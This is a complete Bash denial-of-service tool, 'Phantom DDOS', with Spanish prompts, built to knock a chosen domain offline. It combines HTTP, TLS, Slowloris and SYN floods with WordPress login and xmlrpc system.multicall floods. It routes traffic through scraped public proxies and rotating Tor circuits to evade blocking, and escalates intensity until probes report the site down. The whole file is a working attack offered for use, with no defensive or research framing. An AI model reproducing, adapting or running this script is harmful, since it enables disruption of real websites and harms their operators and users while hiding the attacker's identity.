#!/usr/bin/env bash
# ╔══════════════════════════════════════════════════════════════╗
# ║  Phantom DDOS — saturación multivector con rotación de IP    ║
# ║  autor Phantom Security Suite                                ║
# ╚══════════════════════════════════════════════════════════════╝
# Uso: bash phantom.sh [-d dominio] [-t segundos] [-m modo] [-p proxies.txt]
# Modos: 1 mixto (directo+proxy) · 2 solo rotación · 3 solo directo · 4 máximo (+Tor)
set -u

VERSION="2.0"
TARGET=""; DURATION=600; MODE=1; PROXYFILE=""; USE_TOR=0
BASE=""; IP=""
WORK="$(mktemp -d /tmp/phantom.XXXXXX)"
POOL=(); PIDS=(); TLS=(); NPING_PID=""; TOR_PID=""
STAGE=0; RAMP=(60 130 200 270)
PROBES=0; FAILS=0; SLOW=0; BASE_T=0; OK_REQ=0

C1='\033[36m'; C2='\033[35m'; CG='\033[32m'; CY='\033[33m'; CR='\033[31m'
CD='\033[90m'; CW='\033[97m'; N='\033[0m'
UA='Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36'

banner(){
  clear 2>/dev/null || true

  printf "${C1}"
  printf '%s' '██████╗ ██╗  ██╗ █████╗ ███╗   ██╗████████╗ '
  printf "\033[38;5;208m"
  printf '%s\n' '██████╗ ██████╗  ██████╗ ███████╗'

  printf "${C1}"
  printf '%s' '██╔══██╗██║  ██║██╔══██╗████╗  ██║╚══██╔══╝ '
  printf "\033[38;5;208m"
  printf '%s\n' '██╔══██╗██╔══██╗██╔═══██╗██╔════╝'

  printf "${C1}"
  printf '%s' '██████╔╝███████║███████║██╔██╗ ██║   ██║    '
  printf "\033[38;5;208m"
  printf '%s\n' '██║  ██║██║  ██║██║   ██║███████╗'

  printf "${C1}"
  printf '%s' '██╔═══╝ ██╔══██║██╔══██║██║╚██╗██║   ██║    '
  printf "\033[38;5;208m"
  printf '%s\n' '██║  ██║██║  ██║██║   ██║╚════██║'

  printf "${C1}"
  printf '%s' '██║     ██║  ██║██║  ██║██║ ╚████║   ██║    '
  printf "\033[38;5;208m"
  printf '%s\n' '██████╔╝██████╔╝╚██████╔╝███████║'

  printf "${C1}"
  printf '%s' '╚═╝     ╚═╝  ╚═╝╚═╝  ╚═╝╚═╝  ╚═══╝   ╚═╝    '
  printf "\033[38;5;208m"
  printf '%s\n' '╚═════╝ ╚═════╝  ╚═════╝ ╚══════╝'

  printf "${N}"
  printf "${C2}        Herramienta de ataques de Denegación de Servicio${N}\n"
  printf "${CD}        v%s  ·  autor Phantom Security Suite  ·  mac + linux${N}\n\n" "$VERSION"
}
g(){ printf "${CG}%s${N}\n" "$*"; }
y(){ printf "${CY}%s${N}\n" "$*"; }
r(){ printf "${CR}%s${N}\n" "$*"; }
d(){ printf "${CD}%s${N}\n" "$*"; }

usage(){ cat <<EOF
Uso: bash phantom.sh [-d dominio] [-t segundos] [-m modo] [-p proxies.txt]

  -d  dominio a tumbar (si se omite, lo pregunta)
  -t  duración en segundos (por defecto 600)
  -m  1 mixto · 2 solo rotación · 3 solo directo · 4 máximo con Tor (por defecto 1)
  -p  fichero propio de proxies ip:puerto, uno por línea

Modos:
  1  directo + rotación de proxies   (equilibrado)
  2  solo rotación de proxies        (sigiloso, no quema tu IP)
  3  solo directo                    (máxima potencia bruta)
  4  todo + Tor                      (más IPs, más lento)
EOF
}

report(){
  local pct=0
  [ "$PROBES" -gt 0 ] && pct=$(( FAILS * 100 / PROBES ))
  echo
  printf "${CD}──────────────────────────────────────────────${N}\n"
  printf "  dominio      : %s (%s)\n" "$TARGET" "$IP"
  printf "  base inicial : %ss\n" "$BASE_T"
  printf "  sondeos      : %s   fallos: %s (%s%%)   lentos: %s\n" "$PROBES" "$FAILS" "$pct" "$SLOW"
  printf "  ramps        : %s   proxies vivos: %s\n" "$STAGE" "${#POOL[@]}"
  if [ "$pct" -ge 50 ]; then g "  VEREDICTO: SITIO CAÍDO"
  elif [ "$pct" -ge 20 ]; then y "  VEREDICTO: degradado severo, no caído completamente"
  else r "  VEREDICTO: Soporto el ataque — sube duración, modo 4 o añade proxies"; fi
  printf "${CD}──────────────────────────────────────────────${N}\n"
  printf "${C2}  autor IvanPerCar${N}\n\n"
}

cleanup(){
  y "[*] segando los procesos..."
  kill "${PIDS[@]+"${PIDS[@]}"}" 2>/dev/null
  kill "${TLS[@]+"${TLS[@]}"}" 2>/dev/null
  pkill -f "openssl s_client" 2>/dev/null
  pkill -f "phantom_rot" 2>/dev/null
  killall slowhttptest nping wrk hey 2>/dev/null || pkill -x slowhttptest 2>/dev/null
  [ -n "$TOR_PID" ] && kill "$TOR_PID" 2>/dev/null
  rm -rf "$WORK"
}
finish(){ cleanup; report; exit 0; }
trap finish INT TERM

# ── argumentos ────────────────────────────────────────────
while getopts "d:t:m:p:h" o; do
  case "$o" in
    d) TARGET="$OPTARG" ;;
    t) DURATION="$OPTARG" ;;
    m) MODE="$OPTARG" ;;
    p) PROXYFILE="$OPTARG" ;;
    h) banner; usage; exit 0 ;;
    *) usage; exit 1 ;;
  esac
done

banner

if [ -z "$TARGET" ]; then
  printf "${CW}Dominio a tumbar: ${N}"
  read -r TARGET
fi
[ -n "$TARGET" ] || { r "sin dominio no podemos iniciar el ataque"; exit 1; }
TARGET="${TARGET#http://}"; TARGET="${TARGET#https://}"; TARGET="${TARGET%%/*}"
BASE="https://$TARGET"

if [ -z "$PROXYFILE" ]; then
  printf "${CW}Modo [1 mixto · 2 solo rotación · 3 solo directo · 4 máximo]: ${N}"
  read -r MODE
  MODE="${MODE:-1}"
fi

case "$MODE" in 1|2|3|4) ;; *) MODE=1 ;; esac
[ "$MODE" = "4" ] && USE_TOR=1
[ "$MODE" = "2" ] && USE_TOR=1

printf "${CW}Duración en segundos [600]: ${N}"
read -r DUR
[ -n "${DUR:-}" ] && DURATION="$DUR"
echo

# ── sistema ───────────────────────────────────────────────
OS="$(uname -s)"
case "$OS" in
  Darwin) PM="brew" ;;
  Linux)
    if command -v apt-get >/dev/null; then PM="apt"
    elif command -v dnf >/dev/null; then PM="dnf"
    elif command -v pacman >/dev/null; then PM="pacman"
    elif command -v zypper >/dev/null; then PM="zypper"
    else r "no reconozco el gestor de paquetes"; exit 1; fi ;;
  *) r "sistema no soportado: $OS"; exit 1 ;;
esac
d "sistema: $OS / gestor: $PM"

SUDO=""
[ "$(id -u)" -ne 0 ] && SUDO="sudo"
if [ -n "$SUDO" ]; then $SUDO -v || { r "hace falta sudo"; exit 1; }; fi

# ── dependencias a la fuerza ──────────────────────────────
pkg(){ # $@ = paquetes
  case "$PM" in
    brew) brew install "$@" >/dev/null 2>&1 ;;
    apt)  $SUDO apt-get install -y "$@" >/dev/null 2>&1 ;;
    dnf)  $SUDO dnf install -y "$@" >/dev/null 2>&1 ;;
    pacman) $SUDO pacman -Sy --noconfirm "$@" >/dev/null 2>&1 ;;
    zypper) $SUDO zypper -n install "$@" >/dev/null 2>&1 ;;
  esac
}

install_hey(){
  command -v hey >/dev/null && return 0
  if command -v go >/dev/null; then
    GOFLAGS=-mod=mod go install github.com/rakyll/hey@latest >/dev/null 2>&1
    [ -x "$(go env GOPATH)/bin/hey" ] && cp "$(go env GOPATH)/bin/hey" /usr/local/bin/ 2>/dev/null || \
      $SUDO cp "$(go env GOPATH)/bin/hey" /usr/local/bin/ 2>/dev/null
    command -v hey >/dev/null && return 0
  fi
  local arch; arch="$(uname -m)"
  case "$arch" in x86_64|amd64) arch=amd64 ;; arm64|aarch64) arch=arm64 ;; esac
  local url="https://github.com/rakyll/hey/releases/latest/download/hey_linux_${arch}"
  [ "$OS" = "Darwin" ] && url="https://github.com/rakyll/hey/releases/latest/download/hey_darwin_${arch}"
  curl -sL "$url" -o "$WORK/hey" 2>/dev/null && chmod +x "$WORK/hey" && \
    { $SUDO mv "$WORK/hey" /usr/local/bin/hey 2>/dev/null || mv "$WORK/hey" "$HOME/.local/bin/hey" 2>/dev/null; }
}

y "[*] instalando dependencias..."
if [ "$PM" = "apt" ]; then $SUDO apt-get update -qq >/dev/null 2>&1; fi
pkg curl dnsutils bind-utils 2>/dev/null
command -v dig >/dev/null || pkg bind9-dnsutils dnsutils bind-utils
pkg nmap slowhttptest
pkg wrk 2>/dev/null
install_hey
[ "$PM" = "brew" ] && { command -v hping3 >/dev/null || brew install parsa222/tap/hping3 >/dev/null 2>&1; }
[ "$USE_TOR" = "1" ] && { command -v tor >/dev/null || pkg tor; }

for f in curl dig nping slowhttptest hey; do
  command -v "$f" >/dev/null || { r "no pude instalar $f, aborto"; exit 1; }
done
command -v wrk >/dev/null && g "[ok] wrk" || y "[!] wrk no disponible, sigo con hey"
g "[ok] dependencias listas"

# ── objetivo ──────────────────────────────────────────────
IP="$(dig +short A "$TARGET" 2>/dev/null | grep -E '^[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+$' | head -1)"
[ -n "$IP" ] || { r "$TARGET no resuelve"; exit 1; }
echo "objetivo: $TARGET → $IP"
dig +short NS "$TARGET" 2>/dev/null | grep -qi cloudflare && y "[!] Cloudflare delante: mides el CDN"

BASE_T="$(curl -o /dev/null -s -m 10 -w '%{time_total}' "$BASE/?i=$RANDOM" 2>/dev/null || echo 0)"
[ "$(awk "BEGIN{print ($BASE_T>0)}")" = "1" ] || { r "el sitio ya no responde"; exit 1; }
echo "latencia base: ${BASE_T}s"

# ── límites ───────────────────────────────────────────────
if [ "$OS" = "Darwin" ]; then
  $SUDO launchctl limit maxfiles 65535 200000 2>/dev/null
  ulimit -n 20000 2>/dev/null || ulimit -n 10240 2>/dev/null
else
  ulimit -n 65535 2>/dev/null
fi
ulimit -u 8192 2>/dev/null

# ── proxies ───────────────────────────────────────────────
SRC=(
 "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt"
 "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt"
 "https://raw.githubusercontent.com/proxifly/free-proxy-list/main/proxies/protocols/http/data.txt"
 "https://raw.githubusercontent.com/clarketm/proxy-list/master/proxy-list-raw.txt"
)

test_proxy(){
  local p="$1" c
  c="$(curl -x "http://$p" -m 6 -s -o /dev/null -w '%{http_code}' -A "$UA" "$BASE/?tp=$RANDOM" 2>/dev/null)"
  case "$c" in ""|000) ;; *) printf '%s\n' "$p" ;; esac
}
export -f test_proxy 2>/dev/null || true

fetch_pool(){
  local i
  for u in "${SRC[@]}"; do
    curl -s -m 20 -A "$UA" "$u" 2>/dev/null | grep -Eo '[0-9]{1,3}(\.[0-9]{1,3}){3}:[0-9]{2,5}'
  done >> "$WORK/cand.txt"
  sort -u "$WORK/cand.txt" -o "$WORK/cand.txt" 2>/dev/null
}

y "[*] recogiendo proxies públicos..."
if [ -n "$PROXYFILE" ] && [ -f "$PROXYFILE" ]; then
  cp "$PROXYFILE" "$WORK/cand.txt"; d "usando tu lista: $PROXYFILE"
else
  fetch_pool
fi
d "candidatos: $(wc -l < "$WORK/cand.txt" | tr -d ' ')"

y "[*] probando proxies contra el objetivo (60 en paralelo)..."
: > "$WORK/good.txt"
if [ -s "$WORK/cand.txt" ]; then
  if command -v parallel >/dev/null; then
    tr -d '\r' < "$WORK/cand.txt" | parallel -j 60 --no-notice "bash -c '$(declare -f test_proxy); test_proxy {}'" >> "$WORK/good.txt" 2>/dev/null
  else
    tr -d '\r' < "$WORK/cand.txt" | xargs -P 60 -I{} bash -c "c=\$(curl -x http://{} -m 6 -s -o /dev/null -w '%{http_code}' -A '$UA' '$BASE/?tp=\$RANDOM'); case \"\$c\" in ''|000) ;; *) echo {} ;; esac" >> "$WORK/good.txt" 2>/dev/null
  fi
fi
sort -u "$WORK/good.txt" -o "$WORK/good.txt" 2>/dev/null
while IFS= read -r l; do [ -n "$l" ] && POOL+=("$l"); done < "$WORK/good.txt"
echo "proxies vivos: ${#POOL[@]}"
if [ "${#POOL[@]}" -eq 0 ]; then y "[!] sin proxies vivos, el modo rotación no aportará"; fi

# ── Tor ───────────────────────────────────────────────────
if [ "$USE_TOR" = "1" ] && command -v tor >/dev/null; then
  y "[*] levantando Tor (rotación de salida cada 12 s)..."
  tor --SocksPort 9050 --ControlPort 9051 --CookieAuthentication 0 --DataDirectory "$WORK/tor" >/dev/null 2>&1 &
  TOR_PID=$!
  sleep 6
  POOL+=("socks5h://127.0.0.1:9050")
  ( while :; do sleep 12; printf 'AUTHENTICATE\r\nSIGNAL NEWNYM\r\nQUIT\r\n' | nc -w 2 127.0.0.1 9051 >/dev/null 2>&1; done ) &
  PIDS+=($!)
fi

# ── vectores ──────────────────────────────────────────────
cat > "$WORK/rnd.lua" <<'LUA'
wrk.method = "GET"
function request()
  return wrk.format("GET", "/?cb=" .. math.random(1000000000),
    { ["User-Agent"] = "Mozilla/5.0 (Macintosh) segadora", ["Cache-Control"] = "no-cache" })
end
LUA

cat > "$WORK/xml.xml" <<'XML'
<?xml version="1.0"?><methodCall><methodName>system.multicall</methodName><params><param><value><array><data><value><struct><member><name>methodName</name><value><string>wp.getUsersBlogs</string></value></member><member><name>params</name><value><array><data><value><string>admin</string></value><string>x</string></data></array></value></member></struct></value></data></array></value></param></params></methodCall>
XML

http_flood(){ command -v wrk >/dev/null && { wrk -t6 -c"$1" -d"$((DURATION+120))s" -s "$WORK/rnd.lua" "$BASE/" >/dev/null 2>&1 & PIDS+=($!); }; }

tls_flood(){
  local i
  for i in $(seq 1 "$1"); do
    ( while :; do
        printf 'GET /?t=%s HTTP/1.1\r\nHost: %s\r\nUser-Agent: segadora\r\nConnection: close\r\n\r\n' "$RANDOM" "$TARGET" \
          | openssl s_client -connect "$IP:443" -servername "$TARGET" -quiet -no_ign_eof >/dev/null 2>&1
      done ) & TLS+=($!)
  done
}

login_flood(){
  local i
  for i in $(seq 1 "$1"); do
    hey -z "$((DURATION+120))s" -c 40 -m POST -T "application/x-www-form-urlencoded" \
      -H "User-Agent: $UA" -d "log=admin$i$RANDOM&pwd=$RANDOM&wp-submit=Acceder" \
      "$BASE/wp-login.php" >/dev/null 2>&1 & PIDS+=($!)
  done
}

xml_flood(){
  local i
  for i in $(seq 1 "$1"); do
    hey -z "$((DURATION+120))s" -c 25 -m POST -T "text/xml" -D "$WORK/xml.xml" \
      "$BASE/xmlrpc.php" >/dev/null 2>&1 & PIDS+=($!)
  done
}

rotator(){
  local n=${#POOL[@]} p r
  while :; do
    [ "$n" -eq 0 ] && { sleep 1; continue; }
    p="${POOL[$(( RANDOM % n ))]}"
    r=$(( RANDOM % 10 ))
    case "$r" in
      0) curl -x "$p" -m 7 -s -o /dev/null -A "$UA" -X POST -d "log=admin$RANDOM&pwd=$RANDOM" "$BASE/wp-login.php" 2>/dev/null ;;
      1) curl -x "$p" -m 7 -s -o /dev/null -A "$UA" "$BASE/xmlrpc.php" 2>/dev/null ;;
      2) curl -x "$p" -m 7 -s -o /dev/null -A "$UA" "$BASE/wp-json/wp/v2/posts?per_page=100" 2>/dev/null ;;
      *) curl -x "$p" -m 7 -s -o /dev/null -A "$UA" -H 'Cache-Control: no-cache' "$BASE/?rz=$RANDOM$RANDOM" 2>/dev/null ;;
    esac
  done
}

rotate_start(){ local i; for i in $(seq 1 "$1"); do rotator & PIDS+=($!); done; }

refresh_pool(){
  ( while :; do
      sleep 180
      : > "$WORK/cand.txt"; fetch_pool
      while IFS= read -r p; do
        c="$(curl -x "http://$p" -m 5 -s -o /dev/null -w '%{http_code}' "$BASE/?tp=$RANDOM" 2>/dev/null)"
        case "$c" in ""|000) ;; *) case " ${POOL[*]} " in *" $p "*) ;; *) POOL+=("$p") ;; esac ;; esac
      done < <(head -400 "$WORK/cand.txt")
    done ) & PIDS+=($!)
}

resyn(){ kill "$NPING_PID" 2>/dev/null; $SUDO nping --tcp -p 80 --flags syn --source-port random --rate "$1" -c 0 "$IP" >/dev/null 2>&1 & NPING_PID=$!; }

ramp(){
  case "$1" in
    1) [ "$MODE" != "2" ] && { http_flood 250; tls_flood 80; login_flood 2; }; rotate_start 60; resyn 12000 ;;
    2) [ "$MODE" != "2" ] && { http_flood 300; tls_flood 120; xml_flood 2; }; rotate_start 80; resyn 20000 ;;
    3) [ "$MODE" != "2" ] && { http_flood 350; tls_flood 150; login_flood 2; }; rotate_start 100; resyn 30000 ;;
    4) [ "$MODE" != "2" ] && { http_flood 400; tls_flood 200; xml_flood 2; }; rotate_start 120; resyn 40000 ;;
  esac
  y "[ramp $1] intensidad subida — fallos $FAILS/$PROBES · proxies ${#POOL[@]}"
}

probe(){
  local out code t
  out="$(curl -o /dev/null -s -m 8 -w '%{http_code} %{time_total}' "$BASE/?p=$RANDOM" 2>/dev/null)" || out="000 8"
  code="${out%% *}"; t="${out##* }"
  PROBES=$((PROBES+1))
  case "$code" in 200|301|302|403|404) ;; *) FAILS=$((FAILS+1)) ;; esac
  [ "$(awk "BEGIN{print ($t>4)}")" = "1" ] && SLOW=$((SLOW+1))
  printf "\r  %s  %ss  fallos:%s/%s  proxies:%s   " "$code" "$t" "$FAILS" "$PROBES" "${#POOL[@]}"
}

# ── arranque ──────────────────────────────────────────────
echo
g "[*] Ctrl+C para parar antes de tiempo."
[ "$MODE" != "2" ] && { slowhttptest -c 2000 -H -g -o "$WORK/loris" -i 5 -r 400 -t GET -u "$BASE/" -x 24 -p 5 >/dev/null 2>&1 & PIDS+=($!); }
[ "$MODE" != "2" ] && { http_flood 200; tls_flood 60; login_flood 2; resyn 6000; }
[ "$MODE" != "3" ] && rotate_start 40
refresh_pool
echo

START=$(date +%s)
while :; do
  EL=$(( $(date +%s) - START ))
  [ "$EL" -ge "$DURATION" ] && break
  probe
  if [ "$STAGE" -lt "${#RAMP[@]}" ] && [ "$EL" -ge "${RAMP[$STAGE]}" ]; then STAGE=$((STAGE+1)); ramp "$STAGE"; fi
  sleep 4
done

finish
